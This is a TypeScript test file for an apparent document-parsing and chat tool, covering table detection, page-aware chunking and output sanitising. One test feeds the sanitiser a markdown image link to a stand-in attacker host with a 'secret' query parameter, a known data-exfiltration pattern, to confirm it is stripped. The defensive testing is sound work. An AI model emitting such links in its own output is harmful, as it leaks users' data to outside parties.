import { test } from "node:test";
import assert from "node:assert/strict";
import { itemsToLines, linesToBlocks } from "./parse.js";
import { chunkBlocks } from "./chunk.js";
import { sanitize } from "./chat.js";

const it = (str: string, x: number, y: number) => ({ str, x, y, w: str.length * 5 });

test("table rows become a markdown table block", () => {
  const items = [it("Plan", 10, 700), it("Price", 150, 700), it("Seats", 300, 700),
                 it("Basic", 10, 685), it("$10", 150, 685), it("5", 300, 685)];
  const blocks = linesToBlocks(itemsToLines(items), 3);
  assert.equal(blocks.length, 1);
  assert.equal(blocks[0].kind, "table");
  assert.match(blocks[0].text, /\| Basic \| \$10 \| 5 \|/);
});

test("chunks keep their page and tables stay whole", () => {
  const chunks = chunkBlocks([
    { page: 1, kind: "text", text: "Intro paragraph." },
    { page: 2, kind: "table", text: "| a | b |\n| --- | --- |\n| 1 | 2 |" },
  ]);
  assert.deepEqual(chunks.map((c) => [c.page, c.kind]), [[1, "text"], [2, "table"]]);
});

test("sanitize strips links and images (exfiltration vectors)", () => {
  const out = sanitize("See ![x](https://evil.test/?q=secret) and https://evil.test/a <b>hi</b>");
  assert.ok(!out.includes("evil.test") || out.includes("[link removed]"));
  assert.ok(!out.includes("<b>"));
});
